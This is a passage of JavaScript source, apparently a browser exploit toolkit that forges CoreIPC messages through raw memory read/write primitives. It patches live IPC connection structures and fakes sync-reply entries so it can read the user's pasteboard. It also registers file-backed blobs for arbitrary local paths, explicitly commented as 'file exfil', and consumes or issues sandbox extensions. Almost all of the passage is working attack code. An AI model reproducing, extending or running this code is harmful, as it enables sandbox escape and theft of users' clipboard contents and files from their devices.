        if (opts) for (var k1 in opts) o[k1] = opts[k1];
        var body = bytesOf(msg.body != null ? msg.body : o.body);
        if (!body || body.length < 16) return fail("body-len");
        var name = Number(o.name != null ? o.name : u16le(body, 2));
        if (!(name >= 0 && name <= 0xffff)) return fail("name");
        if (u16le(body, 2) !== name) return fail("header-mismatch");
        if (!(name >= 0x10e6)) return fail("not-sync", { name: hx(name) });
        var S = coerceU64(o.syncRequestID != null ? o.syncRequestID : o.S);
        if (S === null || S === 0n) return fail("syncRequestID");
        if (u64le(body, 0x10) !== S)
          return fail("syncid-mismatch", { bodySyncID: hx(u64le(body, 0x10)), want: hx(S) });
        var isNet = (o.connection === "net" || o.connection === "Net");
        var wopts = {};
        for (var k2 in o) wopts[k2] = o[k2];
        wopts.connection = isNet ? "net" : "parent";
        var env = makeEnv(win);
        if (env.e) return fail(env.e, env);
        var g = coreGates(env);
        if (!g.ok) return fail("gate", { gates: g.gates, why: g.why });
        var mem = g.mem;
        var a = isNet ? netAnchorWith(env, mem) : anchorWith(env, mem);
        if (a.e) return fail("anchor", a);
        var conn = a._conn;
        var preWakes = [];
        var w0 = wake(wopts);
        preWakes.push(w0);
        if (!w0.ok) return fail("wake-pre", { wake: w0 });
        function pendingCheck() {
          var s = snapConn(mem, conn);
          var idle = idleCheck(s);
          if (idle) return { ok: false, e: "idle", err: idle, conn: brief(s) };
          var h = mem.readBytes(conn + 0xf8n, 0x18);
          if (!h.ok) return { ok: false, e: "pending-read", detail: h };
          var f8 = h.bytes[0], f9 = h.bytes[1];
          var buf = u64le(h.bytes, 8);
          var cap = u32le(h.bytes, 0x10) & 0x7fffffff;
          var size = u32le(h.bytes, 0x14);
          if (f8 !== 0 || f9 !== 1)
            return { ok: false, e: "pending-flags", f8: f8, f9: f9 };
          var bp = normPtr(buf);
          if (!isAddr(bp)) return { ok: false, e: "pending-buf", buf: hx(buf) };
          if (cap < 2) return { ok: false, e: "pending-cap", cap: cap };
          if (size !== 0) return { ok: false, e: "pending-size", size: size };
          if (s.c4c !== 0) return { ok: false, e: "pending-c4c", c4c: s.c4c };
          return { ok: true, buf: bp, cap: cap, size: size, s: s };
        }
        var pc = pendingCheck();
        if (!pc.ok) return fail(pc.e, pc);
        var entry0 = pc.buf, seeded = null;
        var sendOpts = {};
        for (var k3 in wopts) sendOpts[k3] = wopts[k3];
        sendOpts.preWake = false;
        sendOpts.beforeRestore = function (ctx) {
          try {
            var mm = ctx.mem, cc = ctx.conn;
            var hb = mm.readBytes(cc + 0xf8n, 0x18);
            if (!hb.ok) return { ok: false, e: "seed-read", detail: hb };
            var f8 = hb.bytes[0], f9 = hb.bytes[1];
            var bufNow = normPtr(u64le(hb.bytes, 8));
            var capNow = u32le(hb.bytes, 0x10) & 0x7fffffff;
            var sizeNow = u32le(hb.bytes, 0x14);
            if (f8 !== 0 || f9 !== 1 || bufNow !== entry0 ||
                capNow !== pc.cap || sizeNow !== 0)
              return { ok: false, e: "seed-precheck", f8: f8, f9: f9,
                       buf: hx(bufNow), cap: capNow, size: sizeNow };
            if (cc + 0x48n === 0n) return { ok: false, e: "seed-conn" };
            var sF = snapConn(mm, cc);
            if (!sF || sF.connected !== 0 || sF.valid !== 1 ||
                sF.c4c !== 0 || sF.q40 !== ctx.s0.q40 ||
                sF.pad49 !== ctx.s0.pad49)
              return { ok: false, e: "seed-frozen-state", conn: brief(sF) };
            function undoSeed() {
              try {
                mm.writeBytes(entry0 + 8n, new Uint8Array(8));
                mm.writeBytes(cc + 0x10cn, new Uint8Array(4));
              } catch (eU) {}
            }
            var ent = new Uint8Array(0x20);
            var sb = le64(S);
            for (var i = 0; i < 8; i++) ent[i] = sb[i];
            var wr = mm.writeBytes(entry0, ent);
            if (!wr.ok) { undoSeed(); return { ok: false, e: "seed-write", detail: wr }; }
            var sz = new Uint8Array(4); sz[0] = 1;
            var ws = mm.writeBytes(cc + 0x10cn, sz);
            if (!ws.ok) { undoSeed(); return { ok: false, e: "seed-size", detail: ws }; }
            var eb = mm.readBytes(entry0, 0x20);
            var hb2 = mm.readBytes(cc + 0xf8n, 0x18);
            if (!eb.ok || !hb2.ok) return { ok: false, e: "seed-verify-read" };
            var okEntry = u64le(eb.bytes, 0) === S &&
              u64le(eb.bytes, 8) === 0n && u64le(eb.bytes, 0x10) === 0n &&
              u64le(eb.bytes, 0x18) === 0n;
            var okSize = u32le(hb2.bytes, 0x14) === 1;
            var okBuf = normPtr(u64le(hb2.bytes, 8)) === entry0;
            var okCap = (u32le(hb2.bytes, 0x10) & 0x7fffffff) === pc.cap;
            var sN = snapConn(mm, cc);
            var okC = !!(sN && sN.c4c === 0 && sN.q40 === ctx.s0.q40 &&
              sN.pad49 === ctx.s0.pad49 && sN.connected === 0);
            if (!okEntry || !okSize || !okBuf || !okCap || !okC) {
              undoSeed();
              return { ok: false, e: "seed-verify", okEntry: okEntry,
                       okSize: okSize, okBuf: okBuf, okCap: okCap, okC: okC };
            }
            seeded = { entry: hx(entry0), cap: pc.cap, size: 1, S: hx(S) };
            return { ok: true, entry: hx(entry0), S: hx(S) };
          } catch (eSeed) {
            return { ok: false, e: "seed-throw",
                     m: String(eSeed && eSeed.message || eSeed).slice(0, 120) };
          }
        };
        function cleanupEntry() {
          try {
            var w1 = mem.writeBytes(entry0 + 8n, new Uint8Array(8));
            var w2 = mem.writeBytes(conn + 0x10cn, new Uint8Array(4));
            var s = snapConn(mem, conn);
            var out = { ok: !!(w1.ok && w2.ok), writes: [w1, w2],
                        postErr: idleCheck(s), conn: brief(s) };
            return out;
          } catch (eCl) {
            return { ok: false, e: "throw",
                     m: String(eCl && eCl.message || eCl).slice(0, 120) };
          }
        }
        var sr = send({ name: name, dest: u64le(body, 8), body: body }, sendOpts);
        if (!sr || !sr.ok) {
          var clS = seeded ? cleanupEntry() : null;
          return fail("send", { send: sr, preWakes: preWakes, seeded: seeded,
                                cleanup: clS });
        }
        function readEntryDec() {
          var r = mem.readBytes(entry0 + 8n, 8);
          if (!r.ok) return null;
          var p = normPtr(u64le(r.bytes, 0));
          return isAddr(p) ? p : null;
        }
        var decPtr = readEntryDec(), pumpUsed = 0;
        if (!decPtr) {
          var pw = wake(wopts); pumpUsed = 1;
          if (pw.ok) decPtr = readEntryDec();
        }
        if (!decPtr) {
          var cl0 = cleanupEntry();
          return fail("no-reply", { seeded: seeded, pumpUsed: pumpUsed,
            entry: hx(entry0), cleanup: cl0,
            send: { wake: sr.wake, post: sr.post } });
        }
        var db = mem.readBytes(decPtr, 0x58);
        if (!db.ok) {
          var cl1 = cleanupEntry();
          return fail("reply-read", { detail: db, cleanup: cl1 });
        }
        var base = normPtr(u64le(db.bytes, 0));
        var size = u64le(db.bytes, 8);
        var posRaw = u64le(db.bytes, 0x10);
        var flags = db.bytes[0x30];
        var rname = u16le(db.bytes, 0x32);
        var rdest = u64le(db.bytes, 0x38);
        var rsync = u64le(db.bytes, 0x40);
        var attBuf = normPtr(u64le(db.bytes, 0x20));
        var attCap = u32le(db.bytes, 0x28);
        var attCnt = u32le(db.bytes, 0x2c);
        var payloadStart = null;
        if (isAddr(posRaw) && isAddr(base) && posRaw >= base && posRaw <= base + size)
          payloadStart = posRaw;
        else if (posRaw <= size && isAddr(base))
          payloadStart = base + posRaw;
        else if (isAddr(base))
          payloadStart = base + 0x10n;
        var payloadLen = 0;
        if (payloadStart && isAddr(base) && payloadStart >= base &&
            payloadStart <= base + size)
          payloadLen = Number(size - (payloadStart - base));
        var rawPayload = null, rawHex = null;
        if (payloadLen === 0 && payloadStart && isAddr(base) &&
            payloadStart >= base && payloadStart <= base + size) {
          rawPayload = new Uint8Array(0); rawHex = "";
        } else if (payloadLen > 0 && payloadLen <= 0x4000) {
          var pr = readMemChunked(mem, payloadStart, payloadLen);
          if (pr.ok) { rawPayload = pr.bytes; rawHex = hexOf(pr.bytes); }
        }
        var parsed = rawPayload ? parseSyncReplyPayload(name, rawPayload) : null;
        var reply = {
          dec: hx(decPtr), base: hx(base), size: Number(size),
          posRaw: hx(posRaw), payloadStart: hx(payloadStart),
          payloadLen: payloadLen, flags: flags, name: hx(rname),
          dest: hx(rdest), syncReq: hx(rsync),
          attachments: { buf: hx(attBuf), cap: attCap, cnt: attCnt }
        };
        var valid = isAddr(decPtr) && flags === 0 && rdest === S &&
          rsync === 0n && (rname === 0x10e5 || rname === 0x10e0) &&
          rawPayload !== null;
        var cl = cleanupEntry();
        var postS = snapConn(mem, conn);
        var postErr = idleCheck(postS);
        if (!valid)
          return fail("reply-invalid", { reply: reply, rawPayloadHex: rawHex,
            cleanup: cl, seeded: seeded, pumpUsed: pumpUsed });
        return { ok: true, name: hx(name), syncRequestID: hx(S),
          entry: hx(entry0), seeded: seeded, preWakes: preWakes,
          pumpUsed: pumpUsed, reply: reply, rawPayload: rawPayload,
          rawPayloadHex: rawHex, parsed: parsed, cleanup: cl,
          post: { ok: postErr === "", err: postErr, conn: brief(postS) },
          send: { wake: sr.wake, post: sr.post } };
      } catch (e) {
        return fail("throw", { m: String(e && e.message || e).slice(0, 160) });
      }
    }
    function pasteboardChangeCount(opts) {
      opts = opts || {};
      var S = opts.syncRequestID != null ? opts.syncRequestID : 0x5002n;
      var nm = opts.name == null ? "general" : String(opts.name);
      var body = recipes.pasteboardChangeCount(S, nm);
      return sendSyncRead({ name: 0x11b3, body: body, syncRequestID: S }, opts);
    }
    function pasteboardReadString(type, opts) {
      opts = opts || {};
      var t = type == null ? "public.plain-text" : String(type);
      var S = opts.syncRequestID != null ? opts.syncRequestID : 0x5001n;
      var nm = opts.name == null ? "general" : String(opts.name);
      var body = recipes.pasteboardStringForType(S, t, nm);
      return sendSyncRead({ name: 0x11b7, body: body, syncRequestID: S }, opts);
    }
    function pasteboardReadBuffer(type, opts) {
      opts = opts || {};
      var t = type == null ? "public.utf8-plain-text" : String(type);
      var idx = opts.index == null ? 0n : opts.index;
      var S = opts.syncRequestID != null ? opts.syncRequestID : 0x5004n;
      var nm = opts.name == null ? "general" : String(opts.name);
      var body = recipes.pasteboardReadBuffer(S, idx, t, nm);
      return sendSyncRead({ name: 0x11bc, body: body, syncRequestID: S }, opts);
    }
    function pasteboardAllItemInfo(changeCount, opts) {
      opts = opts || {};
      var S = opts.syncRequestID != null ? opts.syncRequestID : 0x5005n;
      var nm = opts.name == null ? "general" : String(opts.name);
      var body = recipes.pasteboardAllItemInfo(S, changeCount, nm, opts.pageID);
      return sendSyncRead({ name: 0x11ae, body: body, syncRequestID: S }, opts);
    }
    function pasteboardTypes(opts) {
      opts = opts || {};
      var S = opts.syncRequestID != null ? opts.syncRequestID : 0x5003n;
      var nm = opts.name == null ? "general" : String(opts.name);
      var body = recipes.pasteboardTypes(S, nm);
      return sendSyncRead({ name: 0x11b9, body: body, syncRequestID: S }, opts);
    }
    function scanOutgoingForMessage(mem, conn, wantName, wantDest) {
      try {
        var hb = mem.readBytes(conn + 0xc0n, 0x28);
        if (!hb.ok) return { e: "outgoing-header", detail: hb };
        var h = hb.bytes;
        var start = u64le(h, 0), end = u64le(h, 8), mask = u64le(h, 16),
            buf = normPtr(u64le(h, 24)), cap = u32le(h, 32);
        if (!isAddr(buf) || cap === 0 || mask === 0n ||
            (mask & (mask + 1n)) !== 0n)
          return { e: "outgoing-deque", cap: cap, mask: hx(mask) };
        var depth = Number((end - start) & mask);
        if (!(depth >= 1 && depth <= 16))
          return { e: "outgoing-depth", depth: depth };
        var names = [], found = null;
        for (var i = 0; i < depth; i++) {
          var idx = (start + BigInt(i)) & mask;
          var pb = mem.readBytes(buf + idx * 8n, 8);
          if (!pb.ok) { names.push("rd"); continue; }
          var p = normPtr(u64le(pb.bytes, 0));
          if (!isAddr(p)) { names.push("bad"); continue; }
          var eb = mem.readBytes(p, 0x238);
          if (!eb.ok) { names.push("meta"); continue; }
          var es = eb.bytes, nm = u16le(es, 0), dst = u64le(es, 8);
          names.push(hx(nm) + "/" + hx(dst));
          if (found || nm !== wantName || dst !== wantDest) continue;
          var ool = u64le(es, 0x10), oolcap = u64le(es, 0x18),
              size = u64le(es, 0x220);
          var base = ool === 0n ? p + 0x20n : normPtr(ool);
          var bcap = ool === 0n ? 0x200n : normPtr(oolcap);
          if (!isAddr(base) || size < 16n || size > bcap || size > 0x1000n) {
            names.push("bodymeta"); continue;
          }
          var bb = mem.readBytes(base, Number(size));
          if (!bb.ok) { names.push("body"); continue; }
          found = { enc: hx(p), size: Number(size), body: bb.bytes,
                    bodyHex: hexOf(bb.bytes), name: nm, dest: dst };
        }
        if (!found) return { e: "not-found", names: names, depth: depth };
        found.names = names; found.depth = depth;
        return found;
      } catch (e) {
        return { e: "throw",
                 m: String(e && e.message || e).slice(0, 120) };
      }
    }
    function bindBlob(url, srcURL, tail, opts) {
      opts = opts || {};
      var u = String(url == null ? "" : url);
      var su = String(srcURL == null ? "" : srcURL);
      var t = bytesOf(tail);
      if (!u.length || !su.length || !t || !t.length ||
          u.indexOf("\0") >= 0 || su.indexOf("\0") >= 0)
        return fail("arg");
      var body = recipes.registerBlobURL(u, su, t, opts.pad);
      if (body.length > 0x1000) return fail("len");
      var o = {};
      for (var k in opts) if (k !== "pad") o[k] = opts[k];
      return sendNet({ name: 0x0269, dest: 0n, body: body }, o);
    }
    /* One-call file exfil preparation: 0x026d internal file-backed blob +
       0x0269 public blob URL bound with the page's captured PolicyContainer
       /topOrigin tail.  Caller then page-fetch(result.blobURL). */
    function registerFileBlob(path, opts) {
      opts = opts || {};
      var p = String(path == null ? "" : path);
      if (!p.length || p.charAt(0) !== "/" || p.indexOf("\0") >= 0)
        return fail("arg");
      var ct = opts.contentType == null ? "text/plain" :
        String(opts.contentType);
      if (ct.indexOf("\0") >= 0) return fail("contentType");
      var origin = "";
      try {
        origin = (win.location && win.location.origin) ?
          String(win.location.origin) : "";
      } catch (eO) {}
      if (!origin && opts.origin) origin = String(opts.origin);
      if (!origin) return fail("origin");
      var internalURL = opts.internalURL ||
        ("blob:blobinternal:///" + uuid4ForWin(win));
      var srcURL = opts.srcURL ||
        ("blob:" + origin + "/00000000-0000-0000-0000-000000000000");
      var publicURL = opts.publicURL ||
        ("blob:" + origin + "/" + uuid4ForWin(win));
      var template = null;
      if (opts.templateBody != null) {
        template = parseBlobBindTemplate(opts.templateBody);
      } else if (opts.tail != null) {
        var tt = bytesOf(opts.tail);
        if (!tt || !tt.length) return fail("tail");
        template = { ok: true, tail: tt, pad: bytesOf(opts.pad) ||
          new Uint8Array(0) };
      }
      if (template && template.ok === false) return fail("template", template);
      var templateBlob = null, createdURLs = [];
      var cap = { ctx: null, found: null, err: "" };
      if (!template) {
        try {
          if (typeof win.Blob !== "function" || !win.URL ||
              typeof win.URL.createObjectURL !== "function")
            return fail("no-blob-api");
          templateBlob = new win.Blob(["oe-blob-template"],
                                      { type: "text/plain" });
        } catch (eB) {
          return fail("blob-api", { m: String(eB && eB.message || eB)
            .slice(0, 120) });
        }
      }
      var skipKeys = { contentType: 1, internalURL: 1, srcURL: 1,
        publicURL: 1, templateBody: 1, tail: 1, pad: 1, origin: 1 };
      var sendOpts = {};
      for (var k in opts) if (!skipKeys[k]) sendOpts[k] = opts[k];
      var userAF = opts.afterFreeze;
      sendOpts.afterFreeze = function (ctx) {
        cap.ctx = ctx;
        if (typeof userAF === "function") userAF(ctx);
      };
      if (!template) {
        sendOpts.trigger = function () {
          try {
            var cu = win.URL.createObjectURL(templateBlob);
            if (cu) createdURLs.push(String(cu));
          } catch (eC) {
            cap.err = String(eC && eC.message || eC).slice(0, 120);
          }
          if (cap.ctx && !cap.found)
            cap.found = scanOutgoingForMessage(cap.ctx.mem, cap.ctx.conn,
                                               0x0269, 0n);
        };
      }
      var body026d = recipes.registerBlob(internalURL, srcURL, p, ct);
      if (body026d.length > 0x1000) return fail("len");
      var rb = sendNet({ name: 0x026d, dest: 0n, body: body026d }, sendOpts);
      if (!rb || rb.ok !== true || rb.delivered !== true) {
        return { ok: false, path: p, internalURL: internalURL,
          srcURL: srcURL, publicURL: publicURL,
          e: "register:" + (rb ? (rb.e || "notdelivered") : "throw"),
          register: rb, captureErr: cap.err || null };
      }
      if (!template) {
        if (!cap.found || !cap.found.body) {
          return { ok: false, path: p, internalURL: internalURL,
            srcURL: srcURL, publicURL: publicURL,
            e: "capture:" + (cap.err || (cap.found && cap.found.e) || "empty"),
            register: rb, captureErr: cap.err || null,
            captured: cap.found || null };
        }
        template = parseBlobBindTemplate(cap.found.body);
        if (!template || template.ok !== true) {
          return { ok: false, path: p, internalURL: internalURL,
            srcURL: srcURL, publicURL: publicURL,
            e: "template", register: rb, templateErr: template };
        }
      }
      var bindBody = recipes.registerBlobURL(publicURL, internalURL,
                                              template.tail, template.pad);
      if (bindBody.length > 0x1000) return fail("bind-len");
      var bindOpts = {};
      for (var k2 in opts) {
        if (skipKeys[k2] || k2 === "afterFreeze" || k2 === "trigger") continue;
        bindOpts[k2] = opts[k2];
      }
      if (templateBlob) {
        bindOpts.trigger = function () {
          try {
            var bu = win.URL.createObjectURL(templateBlob);
            if (bu) createdURLs.push(String(bu));
          } catch (eB2) {}
        };
      } else if (typeof opts.trigger === "function") {
        bindOpts.trigger = opts.trigger;
      }
      var bd = sendNet({ name: 0x0269, dest: 0n, body: bindBody }, bindOpts);
      var ok = !!(bd && bd.ok === true && bd.delivered === true);
      return {
        ok: ok, delivered: ok,
        e: ok ? undefined : ("bind:" + (bd ? (bd.e || "notdelivered") :
                                        "throw")),
        path: p, contentType: ct, origin: origin,
        internalURL: internalURL, srcURL: srcURL,
        publicURL: publicURL, blobURL: publicURL,
        template: {
          len: template.len != null ? template.len : null,
          tailLen: template.tail ? template.tail.length : null,
          tailHex: template.tail ? hexOf(template.tail) : null,
          padHex: template.pad ? hexOf(template.pad) : null,
          url: template.url || null, srcURL: template.srcURL || null
        },
        captureErr: cap.err || null, createdURLs: createdURLs,
        register: rb, bind: bd,
        wake: bd && bd.wake, post: bd && bd.post
      };
    }
    function sendNet(msg, opts) {
      var o = {};
      if (opts) for (var k in opts) o[k] = opts[k];
      o.connection = "net";
      return send(msg, o);
    }
    function registerBlob(url, srcURL, path, contentType, opts) {
      var u = String(url == null ? "" : url);
      var su = String(srcURL == null ? "" : srcURL);
      var p = String(path == null ? "" : path);
      var ct = contentType == null ? "text/plain" : String(contentType);
      if (!u.length || !su.length || !p.length || p.charAt(0) !== "/" ||
          u.indexOf("\0") >= 0 || su.indexOf("\0") >= 0 ||
          p.indexOf("\0") >= 0) return fail("arg");
      var body = recipes.registerBlob(u, su, p, ct);
      if (body.length > 0x1000) return fail("len");
      return sendNet({ name: 0x026d, dest: 0n, body: body }, opts || {});
    }
    function registerBlobURL(url, srcURL, tail, opts) {
      opts = opts || {};
      var u = String(url == null ? "" : url);
      var su = String(srcURL == null ? "" : srcURL);
      var t = bytesOf(tail);
      if (!u.length || !su.length || !t || !t.length ||
          u.indexOf("\0") >= 0 || su.indexOf("\0") >= 0)
        return fail("arg");
      var body = recipes.registerBlobURL(u, su, t, opts.pad);
      if (body.length > 0x1000) return fail("len");
      var o = {};
      for (var k in opts) if (k !== "pad") o[k] = opts[k];
      return sendNet({ name: 0x0269, dest: 0n, body: body }, o);
    }
    function consumeGrantedToken(index, opts) {
      var r = readGrantTokens(opts);
      if (!r.ok) return r;
      var valid = (r.tokens || []).filter(function (t) { return t && t.token; });
      var i = index == null ? 0 : Number(index);
      if (!(i >= 0 && i < valid.length))
        return fail("no-token", { tokens: r.tokens, source: r.source });
      var t = valid[i];
      var c = consumeSandboxExtension(t.token, opts);
      c.grantTokens = r;
      c.tokenIndex = i;
      c.tokenRawIndex = t.index;
      c.source = t.source || r.source;
      return c;
    }
    return {
      VERSION: VERSION,
      gates: gates,
      anchor: anchor,
      netAnchor: netAnchor,
      wake: wake,
      netWake: netWake,
      send: send,
      sendRaw: send,
      sendNet: sendNet,
      pumpIncoming: pumpIncoming,
      sendSyncRead: sendSyncRead,
      title: title,
      urlbar: urlbar,
      grantPaths: grantPaths,
      grantPasteboard: grantPasteboard,
      registerBlob: registerBlob,
      registerBlobURL: registerBlobURL,
      bindBlob: bindBlob,
      registerFileBlob: registerFileBlob,
      parseBlobBindTemplate: parseBlobBindTemplate,
      pasteboardChangeCount: pasteboardChangeCount,
      pasteboardReadString: pasteboardReadString,
      pasteboardReadBuffer: pasteboardReadBuffer,
      pasteboardAllItemInfo: pasteboardAllItemInfo,
      pasteboardTypes: pasteboardTypes,
      clipboardString: clipboardString,
      clipboardURL: clipboardURL,
      clipboardWriteString: clipboardString,
      clipboardWriteURL: clipboardURL,
      webExtGetBackgroundPage: webExtGetBackgroundPage,
      webExtActionGetTitle: webExtActionGetTitle,
      webExtStorageGet: webExtStorageGet,
      consumeSandboxExtension: consumeSandboxExtension,
      consumeGrantedToken: consumeGrantedToken,
      issueSandboxExtension: issueSandboxExtension,
      readGrantTokens: readGrantTokens,
      parseSandboxToken: parseSandboxToken,
      buildHeader: buildHeader,
      Enc: Enc,
      recipes: recipes,
      names: COREIPC_NAMES,
      ADDR: COREIPC_ADDR
    };
  }

  function makeApi(win) {
    win = win || root;
    var b2 = makeB2(win);
    var coreipc = makeCoreIPC(win, b2);
    var api = {
      VERSION: VERSION,
      win: win,
      b2: b2,
      coreipc: coreipc,
      gates: function () { return { b2: b2.gates(), coreipc: coreipc.gates() }; },
      attach: function (sysObj, targetWin) {
        var tw = targetWin || win;
        var s = sysObj || (tw && (tw.sys || tw.NCSYS)) || null;
        if (!s || (typeof s !== "object" && typeof s !== "function")) return false;
        try {
          if (tw && tw !== win) {
            b2 = makeB2(tw);
            coreipc = makeCoreIPC(tw, b2);
            api.b2 = b2; api.coreipc = coreipc; api.win = tw;
          }
          s.b2 = b2;
          s.coreipc = coreipc;
          s.callX05B2 = b2.call;
          s.x05b2 = b2.call;
          try {
            if (typeof s.mmap === "function" && s.mmap !== b2.mmap && !s.mmapLegacy)
              s.mmapLegacy = s.mmap;
          } catch (eM) {}
          s.mmap = b2.mmap;
          try {
            if (typeof s.help === "function") {
              var hp = s.help();
              if (hp && typeof hp === "object") {
                hp.b2 = "sys.b2.{gates,call,mmap,machVmUpdate,selfTest} -- Air 24A437 true x0-x5 B2 dispatcher (CG 0x1e8fd8938/0x1e8fdb650, setter 0x2d2905c68 copies), full 6-arg _mmap and _mach_vm_update helpers";
                hp.mmap = "sys.mmap(optsOrPositional) -- alias of sys.b2.mmap, full six-argument _mmap wrapper (addr,len,prot,flags,fd,off); safe validation; legacy fixed anonymous page wrapper remains at sys.mmapLegacy/sys.mapPage/sys.mmapFixed";
                hp.coreipc = "sys.coreipc.{gates,anchor,netAnchor,wake,netWake,send,sendNet,pumpIncoming,sendSyncRead,title,urlbar,grantPaths,grantPasteboard,registerBlob,registerBlobURL,bindBlob,registerFileBlob,pasteboardChangeCount,pasteboardReadString,pasteboardReadBuffer,pasteboardAllItemInfo,pasteboardTypes,clipboardString,clipboardURL,readGrantTokens,consumeSandboxExtension,consumeGrantedToken,issueSandboxExtension,parseSandboxToken} -- A1 Connection+0x48 freeze/patch/wake CoreIPC sender (parent+Net), bounded incoming pump, fake PendingSyncReply pasteboard reads, blob 0x026d/0x0269 exfil and sandbox extension helpers";
              }
            }
          } catch (eH) {}
          return true;
        } catch (e) { return false; }
      }
    };
    return api;
  }

  return {
    VERSION: VERSION,
    MASK: MASK39,
    B2_ADDR: B2_ADDR,
    B2_LAYOUT: B2_LAYOUT,
    B2_NAMES: B2_NAMES,
    COREIPC_ADDR: COREIPC_ADDR,
    makeApi: makeApi,
    makeB2: makeB2,
    makeCoreIPC: makeCoreIPC,
    Enc: Enc,
    buildHeader: buildHeader,
    recipes: recipes,
    parseSandboxToken: parseSandboxToken,
    parseBlobBindTemplate: parseBlobBindTemplate
  };
});
